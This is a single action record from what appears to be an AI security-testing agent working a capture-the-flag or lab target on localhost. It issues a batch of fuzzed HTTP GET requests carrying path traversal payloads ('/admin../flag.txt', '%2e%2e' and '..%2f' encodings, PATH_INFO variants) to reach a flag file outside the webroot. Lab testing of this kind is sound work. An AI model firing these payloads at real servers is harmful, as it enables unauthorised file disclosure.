# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用 alias 穿越与 path-info 变体验证 /admin/ location 能否越出 webroot","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"fuzztag":true,"max-body-size":300,"max-requests":16,"method":"GET","packet":"GET {{params(p)}} HTTP/1.1\r\nHost: 127.0.0.1:33085\r\nUser-Agent: Mozilla/5.0\r\n\r\n","redirect-times":0,"timeout":10,"variables":{"p":["/admin../flag.txt","/admin../index.php","/admin../login.php","/admin../style.css","/admin../admin/index.php","/admin/..%2fflag.txt","/admin/%2e%2e/flag.txt","/admin/index.php/../../flag.txt","/admin/index.php/%2e%2e/%2e%2e/flag.txt","/admin/index.php/..%2f..%2fflag.txt","/admin/./flag.txt","/admin//flag.txt","/admin%2f..%2fflag.txt","/admin/index.php/","/admin/index.php/x","/admin/index.php/../index.php"]}},"identifier":"admin_alias_traversal"}
```

